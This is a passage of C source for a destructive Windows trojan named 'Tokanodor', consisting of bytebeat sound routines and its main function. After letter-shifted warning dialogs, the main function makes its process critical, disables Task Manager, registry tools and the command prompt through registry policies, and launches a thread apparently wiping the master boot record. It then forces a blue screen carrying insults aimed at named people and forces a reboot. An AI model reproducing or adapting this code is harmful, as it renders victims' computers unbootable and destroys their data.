	while (!(waveHdr.dwFlags & WHDR_DONE)) {
		Sleep(1);
	}
	waveOutReset(hWaveOut);
	waveOutUnprepareHeader(hWaveOut, &waveHdr, sizeof(waveHdr));
	HeapFree(hHeap, 0, psSamples);
}
VOID WINAPI sound9() {
	int nSamplesPerSec = 8000, nSampleCount = nSamplesPerSec * 30;
	HANDLE hHeap = GetProcessHeap();
	PSHORT psSamples = (PSHORT)HeapAlloc(hHeap, 0, nSampleCount);
	WAVEFORMATEX waveFormat = { WAVE_FORMAT_PCM, 1, nSamplesPerSec, nSamplesPerSec, 1, 8, 0 };
	WAVEHDR waveHdr = { (PCHAR)psSamples, nSampleCount, 0, 0, 0, 0, NULL, 0 };
	HWAVEOUT hWaveOut;
	waveOutOpen(&hWaveOut, WAVE_MAPPER, &waveFormat, 0, 0, 0);
	for (INT t = 0; t < nSampleCount; t++) {
		BYTE bFreq = (BYTE)(((t >> 11 ^ t >> 4) % 5 * ((t >> 14 & 1 ^ t >> 91 & 9) + 8) * t % 99 + ((3 + (t >> 14 & 3) - (t >> 16 & 1)) / 3 * t % 99 & 64)));//pentoxideR.exe callback, credits to ShuiLongWXZoey!
		((BYTE*)psSamples)[t] = bFreq;
	}
	waveOutPrepareHeader(hWaveOut, &waveHdr, sizeof(waveHdr));
	waveOutWrite(hWaveOut, &waveHdr, sizeof(waveHdr));
	Sleep(nSampleCount * 1000 / nSamplesPerSec);
	while (!(waveHdr.dwFlags & WHDR_DONE)) {
		Sleep(1);
	}
	waveOutReset(hWaveOut);
	waveOutUnprepareHeader(hWaveOut, &waveHdr, sizeof(waveHdr));
	HeapFree(hHeap, 0, psSamples);
}

VOID WINAPI sound10() {
	int nSamplesPerSec = 8000, nSampleCount = nSamplesPerSec * 30;
	HANDLE hHeap = GetProcessHeap();
	PSHORT psSamples = (PSHORT)HeapAlloc(hHeap, 0, nSampleCount);
	WAVEFORMATEX waveFormat = { WAVE_FORMAT_PCM, 1, nSamplesPerSec, nSamplesPerSec, 1, 8, 0 };
	WAVEHDR waveHdr = { (PCHAR)psSamples, nSampleCount, 0, 0, 0, 0, NULL, 0 };
	HWAVEOUT hWaveOut;
	waveOutOpen(&hWaveOut, WAVE_MAPPER, &waveFormat, 0, 0, 0);
	for (INT t = 0; t < nSampleCount; t++) {
		BYTE bFreq = (BYTE)(127 * (int(t * 0.2) & ((int(t * 0.2) >> 4) | (int(t * 0.2) >> 5))) + 1);
		((BYTE*)psSamples)[t] = bFreq;
	}
	waveOutPrepareHeader(hWaveOut, &waveHdr, sizeof(waveHdr));
	waveOutWrite(hWaveOut, &waveHdr, sizeof(waveHdr));
	Sleep(nSampleCount * 1000 / nSamplesPerSec);
	while (!(waveHdr.dwFlags & WHDR_DONE)) {
		Sleep(1);
	}
	waveOutReset(hWaveOut);
	waveOutUnprepareHeader(hWaveOut, &waveHdr, sizeof(waveHdr));
	HeapFree(hHeap, 0, psSamples);
}

VOID WINAPI sound11() {
	int nSamplesPerSec = 11020, nSampleCount = nSamplesPerSec * 30;
	HANDLE hHeap = GetProcessHeap();
	PSHORT psSamples = (PSHORT)HeapAlloc(hHeap, 0, nSampleCount);
	WAVEFORMATEX waveFormat = { WAVE_FORMAT_PCM, 1, nSamplesPerSec, nSamplesPerSec, 1, 8, 0 };
	WAVEHDR waveHdr = { (PCHAR)psSamples, nSampleCount, 0, 0, 0, 0, NULL, 0 };
	HWAVEOUT hWaveOut;
	waveOutOpen(&hWaveOut, WAVE_MAPPER, &waveFormat, 0, 0, 0);
	for (INT t = 0; t < nSampleCount; t++) {
		BYTE bFreq = (BYTE)((((t >> 10) | (t >> 8)) ^ t) * t & 0x7f);
		((BYTE*)psSamples)[t] = bFreq;
	}
	waveOutPrepareHeader(hWaveOut, &waveHdr, sizeof(waveHdr));
	waveOutWrite(hWaveOut, &waveHdr, sizeof(waveHdr));
	Sleep(nSampleCount * 1000 / nSamplesPerSec);
	while (!(waveHdr.dwFlags & WHDR_DONE)) {
		Sleep(1);
	}
	waveOutReset(hWaveOut);
	waveOutUnprepareHeader(hWaveOut, &waveHdr, sizeof(waveHdr));
	HeapFree(hHeap, 0, psSamples);
}

VOID WINAPI sound12() {
	int nSamplesPerSec = 11020, nSampleCount = nSamplesPerSec * 30;
	HANDLE hHeap = GetProcessHeap();
	PSHORT psSamples = (PSHORT)HeapAlloc(hHeap, 0, nSampleCount);
	WAVEFORMATEX waveFormat = { WAVE_FORMAT_PCM, 1, nSamplesPerSec, nSamplesPerSec, 1, 8, 0 };
	WAVEHDR waveHdr = { (PCHAR)psSamples, nSampleCount, 0, 0, 0, 0, NULL, 0 };
	HWAVEOUT hWaveOut;
	waveOutOpen(&hWaveOut, WAVE_MAPPER, &waveFormat, 0, 0, 0);
	for (INT t = 0; t < nSampleCount; t++) {
		BYTE bFreq = (BYTE)((t * (t ^ (t + (t >> 24)) ^ (((t * 4) ^ t) >> 10)) * t / 100000) ^ (int(sin(t & t | t ^ t))));
		((BYTE*)psSamples)[t] = bFreq;
	}
	waveOutPrepareHeader(hWaveOut, &waveHdr, sizeof(waveHdr));
	waveOutWrite(hWaveOut, &waveHdr, sizeof(waveHdr));
	Sleep(nSampleCount * 1000 / nSamplesPerSec);
	while (!(waveHdr.dwFlags & WHDR_DONE)) {
		Sleep(1);
	}
	waveOutReset(hWaveOut);
	waveOutUnprepareHeader(hWaveOut, &waveHdr, sizeof(waveHdr));
	HeapFree(hHeap, 0, psSamples);
}

int WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nShowCmd) {
	InitDPI();
	srand(time(NULL));
	SeedXorshift32((DWORD)time(NULL));
	ShowWindow(GetConsoleWindow(), SW_HIDE);
	CREATE_NO_WINDOW;
	HHOOK hMsgHookA = SetWindowsHookEx(WH_CBT, msgBoxHook, 0, GetCurrentThreadId());
	if (MessageBoxW(NULL, L"Dhyupun! Fvb ohcl yhu h ayvqhu ruvdu hz Tokanodor aoha ohz mbss jhwhjpaf av klslal hss vm fvby khah huk fvby vwlyhapun zfzalt. If jvuapubpun, fvb rllw pu tpuk aoha aol jylhavy (Underwater Tiny Kong & MSAgentRocks324's Imposter) dpss uva il ylzwvuzpisl mvy huf khthnl jhbzlk if aopz ayvqhu huk pa'z opnosf yljvttluklk aoha fvb ybu aopz pu h alzapun cpyabhs thjopul dolyl h zuhwzova ohz illu thkl ilmvyl leljbapvu mvy aol zhrl vm lualyahputlua huk huhsfzpz. Hyl fvb zbyl fvb dhua av ybu aopz?", L"Tokanodor (No Skid)", MB_YESNO | MB_ICONEXCLAMATION | MB_SYSTEMMODAL) == IDNO)
	{
		UnhookWindowsHookEx(hMsgHookA);
		ExitProcess(0);
	}
	else
	{
		CREATE_NO_WINDOW;
		HHOOK hMsgHookA = SetWindowsHookEx(WH_CBT, msgBoxHook, 0, GetCurrentThreadId());
		if (MessageBoxW(NULL, L"Mpuhs dhyupun! Aopz ayvqhu ohz h sva vm klzaybjapcl wvaluaphs. Fvb dpss svzl hss vm fvby khah pm fvb jvuapubl huk aol jylhavy (Underwater Tiny Kong & MSAgentRocks324's Imposter) dpss uva il ylzwvuzpisl mvy huf vm aol khthnl jhbzlk. Aopz pz uva tlhua av il thspjpvbz, iba zptwsf mvy lualyahputlua huk lkbjhapvuhs wbywvzlz. Hyl fvb zbyl fvb dhua av jvuapubl? Aopz pz fvby mpuhs johujl av zavw aopz wyvnyht myvt leljbapvu.", L"Tokanodor (No Skid)", MB_YESNO | MB_ICONEXCLAMATION | MB_SYSTEMMODAL) == IDNO)
		{
			UnhookWindowsHookEx(hMsgHookA);
			ExitProcess(0);
		}
		else
		{
			ProcessIsCritical();
			reg_add(HKEY_CURRENT_USER, L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"DisableTaskMgr", REG_DWORD, 1);
			reg_add(HKEY_CURRENT_USER, L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"DisableRegistryTools", REG_DWORD, 1);
			reg_add(HKEY_CURRENT_USER, L"SOFTWARE\\Policies\\Microsoft\\Windows\\System", L"DisableCMD", REG_DWORD, 2);
			CreateThread(0, 0, KillMBR, 0, 0, 0);
			Sleep(5000);
			HANDLE P1 = CreateThread(0, 0, noskid1, 0, 0, 0);
			HANDLE P1dot1 = CreateThread(0, 0, noskid1d1, 0, 0, 0);
			sound1();
			TerminateThread(P1, 0);
			CloseHandle(P1);
			TerminateThread(P1dot1, 0);
			CloseHandle(P1dot1);
			InvalidateRect(0, 0, 0);
			Sleep(100);
			HANDLE P2 = CreateThread(0, 0, noskid2, 0, 0, 0);
			HANDLE P2dot1 = CreateThread(0, 0, noskid2d1, 0, 0, 0);
			HANDLE P2dot2 = CreateThread(0, 0, noskid2d2, 0, 0, 0);
			sound2();
			TerminateThread(P2, 0);
			CloseHandle(P2);
			TerminateThread(P2dot1, 0);
			CloseHandle(P2dot1);
			TerminateThread(P2dot2, 0);
			CloseHandle(P2dot2);
			InvalidateRect(0, 0, 0);
			Sleep(100);
			HANDLE P3 = CreateThread(0, 0, noskid3, 0, 0, 0);
			HANDLE SpecialP1 = CreateThread(0, 0, noskidball, 0, 0, 0);
			sound3();
			TerminateThread(P3, 0);
			CloseHandle(P3);
			InvalidateRect(0, 0, 0);
			Sleep(100);
			HANDLE P4 = CreateThread(0, 0, noskid4, 0, 0, 0);
			HANDLE SpecialP2 = CreateThread(0, 0, noskidkaboom, 0, 0, 0);
			sound4();
			TerminateThread(P4, 0);
			CloseHandle(P4);
			InvalidateRect(0, 0, 0);
			Sleep(100);
			HANDLE P5 = CreateThread(0, 0, noskid5, 0, 0, 0);
			HANDLE P5dot1 = CreateThread(0, 0, noskid5d1, 0, 0, 0);
			sound5();
			TerminateThread(P5, 0);
			CloseHandle(P5);
			TerminateThread(P5dot1, 0);
			CloseHandle(P5dot1);
			InvalidateRect(0, 0, 0);
			Sleep(100);
			HANDLE P6 = CreateThread(0, 0, noskid6, 0, 0, 0);
			sound6();
			TerminateThread(P6, 0);
			CloseHandle(P6);
			TerminateThread(SpecialP2, 0);
			CloseHandle(SpecialP2);
			InvalidateRect(0, 0, 0);
			Sleep(100);
			HANDLE P7 = CreateThread(0, 0, noskid7, 0, 0, 0);
			sound7();
			TerminateThread(P7, 0);
			CloseHandle(P7);
			InvalidateRect(0, 0, 0);
			Sleep(100);
			HANDLE P8 = CreateThread(0, 0, noskid8, 0, 0, 0);
			HANDLE P8dot1 = CreateThread(0, 0, noskid8d1, 0, 0, 0);
			sound8();
			TerminateThread(P8, 0);
			CloseHandle(P8);
			TerminateThread(P8dot1, 0);
			CloseHandle(P8dot1);
			InvalidateRect(0, 0, 0);
			Sleep(100);
			HANDLE P9 = CreateThread(0, 0, noskid9, 0, 0, 0);
			HANDLE P9dot1 = CreateThread(0, 0, noskid9d1, 0, 0, 0);
			HANDLE P9dot2 = CreateThread(0, 0, noskid9d2, 0, 0, 0);
			HANDLE SpecialP3 = CreateThread(0, 0, noskidkaboom, 0, 0, 0);
			sound9();
			TerminateThread(P9, 0);
			CloseHandle(P9);
			TerminateThread(P9dot1, 0);
			CloseHandle(P9dot1);
			TerminateThread(P9dot2, 0);
			CloseHandle(P9dot2);
			InvalidateRect(0, 0, 0);
			Sleep(100);
			HANDLE P10 = CreateThread(0, 0, noskid10, 0, 0, 0);
			HANDLE P10dot1 = CreateThread(0, 0, noskid10d1, 0, 0, 0);
			sound10();
			TerminateThread(P10, 0);
			CloseHandle(P10);
			TerminateThread(P10dot1, 0);
			CloseHandle(P10dot1);
			InvalidateRect(0, 0, 0);
			Sleep(100);
			HANDLE P11 = CreateThread(0, 0, noskid11, 0, 0, 0);
			sound11();
			TerminateThread(P11, 0);
			CloseHandle(P11);
			InvalidateRect(0, 0, 0);
			Sleep(100);
			HANDLE P12 = CreateThread(0, 0, noskid12, 0, 0, 0);
			HANDLE P12dot1 = CreateThread(0, 0, noskid12d1, 0, 0, 0);
			sound12();
			TerminateThread(P12, 0);
			CloseHandle(P12);
			TerminateThread(P12dot1, 0);
			CloseHandle(P12dot1);
			TerminateThread(SpecialP1, 0);
			CloseHandle(SpecialP1);
			TerminateThread(SpecialP3, 0);
			CloseHandle(SpecialP3);
			InvalidateRect(0, 0, 0);
			Sleep(100);
			BOOLEAN bl;
			DWORD response;
			NRHEdef NtRaiseHardError = (NRHEdef)GetProcAddress(LoadLibraryW(L"ntdll"), "NtRaiseHardError");
			RAPdef RtlAdjustPrivilege = (RAPdef)GetProcAddress(LoadLibraryW(L"ntdll"), "RtlAdjustPrivilege");
			RtlAdjustPrivilege(19, 1, 0, &bl);
			ULONG_PTR args[] = { (ULONG_PTR)"No More Skidded Again!, Without Stolen GDI & Bytebeat Again!, Hate TrisodiumPhospate, ChirsRM_380, KozaResponding2/Elias201478/x0rUnrespond2, UltraDasher965/ultravoider_x86 & N17Pro3426 NOW!" }; //Custom BSOD yay!
			NtRaiseHardError(0xC0000144, 1, 0, (PULONG)args, 6, &response);
			// If the computer is still running, do it the normal way
			HANDLE token;
			TOKEN_PRIVILEGES privileges;

			OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token);

			LookupPrivilegeValue(NULL, SE_SHUTDOWN_NAME, &privileges.Privileges[0].Luid);
			privileges.PrivilegeCount = 1;
			privileges.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

			AdjustTokenPrivileges(token, FALSE, &privileges, 0, (PTOKEN_PRIVILEGES)NULL, 0);

			// The actual restart
			ExitWindowsEx(EWX_REBOOT | EWX_FORCE, SHTDN_REASON_MAJOR_HARDWARE | SHTDN_REASON_MINOR_DISK);
			Sleep(-1);
		}
	}
}
